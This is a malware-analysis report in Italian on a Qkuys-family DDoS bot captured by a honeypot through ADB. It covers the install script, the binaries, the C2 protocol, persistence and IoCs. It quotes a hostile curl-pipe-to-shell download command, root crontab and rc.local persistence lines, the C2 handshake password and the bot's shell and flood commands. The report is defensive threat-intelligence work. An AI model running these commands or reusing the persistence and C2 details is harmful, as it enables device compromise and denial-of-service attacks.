# REPORT 07 — `install.sh` e bot DDoS `7.5Pro` (famiglia Qkuys)

> [!CAUTION]
> Solo analisi statica. I binari restano in quarantena (`chmod 400`) fuori dal repository. Il C2 non è stato contattato.

## 1. Cattura (`2026-12-08`, ADB `5555/tcp`)

| Voce | Valore |
|---|---|
| Sorgente | `45.39.198[.]74` (Subnet Digital LLC, US) |
| Comando ADB | `shell:curl -fsSL hxxp://45.207.157[.]28/install.sh \| sh` (`20:42:31 UTC`) |
| Script | [adb_install_200fcb1b.sh](adb_install_200fcb1b.sh), 1888 byte, SHA-256 `200fcb1b1cce7a455581fc6551cb903d1d37ac67c1b820e846adc9cacf90c967` |
| Server | `45.207.157[.]28` (Akile LTD, `AS61112`, HK): HTTP `:80` e C2 `:9999` |
| Binari | scaricati dal sensore il `2026-12-08` dopo le `21:30 UTC`, dai nomi elencati nello script |

## 2. Cosa fa `install.sh`

1. Sceglie il binario in base a `getprop ro.product.cpu.abi` o `uname -m` (25 nomi `bot_<arch>`; ripiego `bot_armv7`).
2. Lo scarica in `/data/local/tmp/.k<RANDOM><RANDOM>` (o `/tmp`), fino a 20 tentativi con `curl`, `wget` o `busybox wget`.
3. Lo avvia, attende 3 secondi, lo cancella insieme ai log e a sé stesso.
4. Cancella `~/.bash_history`, `~/.ash_history`.

Rispetto a [`qkuys.sh`](../02_Qkuys_28Arch_Botnet/REPORT.md) lo script è molto più corto: niente eliminazione dei concorrenti né persistenza, che ora sono dentro il binario. In più cancella le tracce.

**Stessa famiglia di Qkuys:** stesso server, stessi nomi `bot_<arch>`, stessi percorsi `.svc-mon` / `.svc-daemon` / `.sys-cache` e opzione `--selftest`.

## 3. Binari

16 file distinti. `bot_armv6` è identico a `bot_armv7`. Risposta `404` per `riscv32`, `loongarch64`, `armeb`, `sh4`, `sparc`, `sparc64`, `m68k`, `arc`.

Tutti statici e senza simboli; contengono l'indirizzo del C2 e la versione `7.5Pro`. Quindici riportano il compilatore `clang 18.1.6` di `zig-bootstrap` (compilazione incrociata con Zig); `s390x` no.

| Binario | Byte | SHA-256 |
|---|---|---|
| `bot_x86_64` | 85136 | `a83af1cd22836e54134314e0a22c344e033e49a60c45abf432a0a91a97729ff2` |
| `bot_i386` | 88788 | `621fa142673c566360e09f24bb12c0eb1bafe652deb7e42bacbc550b673c46f3` |
| `bot_arm64` | 88784 | `c84afda7fb55ad0ed6c38cfb46e204c16f9819edd241e5a23b131fe9bfa4ae83` |
| `bot_aarch64_be` | 89144 | `3b41ea0e5c9ed2063f3580b2fedb2be3f67cd2e74e276ff0411403c2d3144f91` |
| `bot_armv7` | 93796 | `7f9386a78d6d744d5bb0feef9ab45e2a5cc094d715c8a0a32bb8e28f8bf29106` |
| `bot_armv5` | 94668 | `b7dc79fda2d2766876e6ef136ccf6db112642f8763878041b891bf9b8c16aea3` |
| `bot_armv4` | 97700 | `0f78ee8120342dae579d1428bf41ae40bd763fe5dd48d93a0657142b6c283134` |
| `bot_mips` | 130812 | `a63f0efc23e1100a5ccc00b2f67d7f22fcd40785f381c30d3bf80cca3af431dc` |
| `bot_mipsel` | 130188 | `cc7f08a19beaf5077019b8c52b7021d3be7039cc54e1de509d22d0c24dfedab3` |
| `bot_mips64` | 148864 | `a1473d52d57980cb447fffb24139ef7d51d3e65737174c11f91d4ec7e9ac7a9b` |
| `bot_mips64el` | 148464 | `bc97d9a33257a1cd975fac7516827f46ff434c17793b0838662f133be69fb372` |
| `bot_ppc` | 106968 | `f8be1e5c8f875c6e663762ed165674e192f02a5ea5b71b1cd55f8151c64c3ddb` |
| `bot_ppc64` | 102272 | `725c5f7df486cace97b17633a5db4f813f9d1b0653aa35869a253406ba65f26d` |
| `bot_ppc64le` | 109592 | `e490415109c5956fd52aa0baf90f05a71580e76af263c9ec25fda75536662c40` |
| `bot_riscv64` | 77104 | `7b66881aede4e372a272a1c078b2789b248d7a376e49839fc1145a6dc92d20df` |
| `bot_s390x` | 682312 | `c2a499017c93e15578c419fb22e5f81d8dde4570f92b4f0cf8a6b9d8e634af41` |

## 4. Protocollo C2 (da `bot_x86_64`)

TCP `45.207.157[.]28:9999`, testo in chiaro, una riga per messaggio.

| Passo | Chi | Messaggio |
|---|---|---|
| 1 | bot | `hello` |
| 2 | server | `Sxoe15007jshHe` (parola fissa: se diversa il bot chiude) |
| 3 | bot | `AGENT <id> <arch> 7.5Pro` |
| 4 | server | `REJECT`, `DENY`, `BUSY`, `ERROR` o `FULL` chiudono la connessione |

`<id>` = `<hostname>-<arch>-<hash djb2 di 8 cifre>`. L'hash è calcolato su hostname, `boot_id` (o MAC) e architettura. Senza hostname usa `router`.

### Comandi

| Comando | Effetto |
|---|---|
| `PING` | risponde `PONG <id>` |
| `stop` | ferma l'attacco |
| `shell64 <base64>` | decodifica ed esegue con `/bin/sh -c` |
| `shell ...`, `start shell ...` | esegue un comando di shell |
| `start <metodo> <bersaglio> <porta> <lotto> <durata> <thread> <dimensione>` | avvia un attacco DDoS |

Metodi: `syn`, `ack`, `tcp`, `tcp_short`, `tcp_conn`, `udp`, `udp_ovh` / `udp-ovh`.

Limiti applicati dal bot:

| Parametro | Regola |
|---|---|
| porta | `0` diventa `80` |
| lotto | pacchetti preparati per ogni invio, al massimo 1024 (`0` o meno: 1024) |
| durata | secondi; `0` significa senza limite |
| thread | da 1 a 512 |
| dimensione | 60–1460 (`syn`, `ack`), fino a 1400 (`tcp*`), 8–1400 con ripiego 64 (`udp*`) |

Forma dei pacchetti e filtri di rete: [TRAFFICO.md](TRAFFICO.md).

Per `udp_ovh` il bot aggiunge `iptables -t raw -I OUTPUT -m mark --mark 0x<casuale> -j NOTRACK` (rimossa alla fine) e svuota la cache di routing.

## 5. Persistenza, mascheramento, concorrenti

- Nomi di processo: `sshd`, `sshd: [service]`, `sshd: [guard]`. `oom_score_adj` a `-1000`.
- Opzioni: `--guard`, `--once`, `--selftest`, `-t`, `-f`, `--foreground`.
- Copie: `/usr/lib/.cache/.svc-mon`, `/var/lib/.local/.svc-daemon`, `/usr/lib/.config/.sys-cache`, `.k` in `/data/local/tmp`, `/tmp`, `/dev/shm`, `/var/tmp`, `/etc`, `/usr/local/bin`, `/opt`, `/mnt`, `/sbin`; guardiano `.g` in `/dev/shm`, `/tmp`, `/var/tmp`.
- Crontab di root: `* * * * * /dev/shm/.g --once` e `@reboot /dev/shm/.g --guard`.
- `rc.local`, `rc.d/rc.local`, `init.d/boot.local`: riga `/dev/shm/.g --guard`.
- Le righe di avvio puntano a `/dev/shm`, che è in memoria: su un Linux normale il file non sopravvive al riavvio.
- File di blocco: `/var/run/.g.lock`, `/tmp/.g.lock`, `/var/run/.stress.lock`, `/tmp/.stress.lock`.
- Concorrenti: termina chi è in ascolto sulla porta TCP `60005`, i processi con nomi `bot`, `bot_<arch>`, `stress_agent` e gli eseguibili `.k*` / `.svc-*`.

## 6. IoC

| Tipo | Valore |
|---|---|
| C2 | `45.207.157[.]28:9999` |
| Download | `hxxp://45.207.157[.]28/install.sh`, `hxxp://45.207.157[.]28/bot_<arch>` |
| Sorgente | `45.39.198[.]74` |
| Rete | `hello` → `Sxoe15007jshHe` → `AGENT ... 7.5Pro` |
| MITRE ATT&CK | T1190, T1059.004, T1105, T1053.003, T1037.004, T1036.004, T1070.003, T1070.004, T1498 |

Regola YARA: [`../../yara/qkuys_bot_75pro.yar`](../../../../yara/qkuys_bot_75pro.yar).

## 7. Limiti

- Analizzato in dettaglio solo `bot_x86_64`; sugli altri sono verificate le stringhe comuni.
- Il traffico di attacco è descritto in [TRAFFICO.md](TRAFFICO.md) a partire dall'analisi statica; non è stato osservato dal vivo.
- Il comportamento del server non è stato osservato.
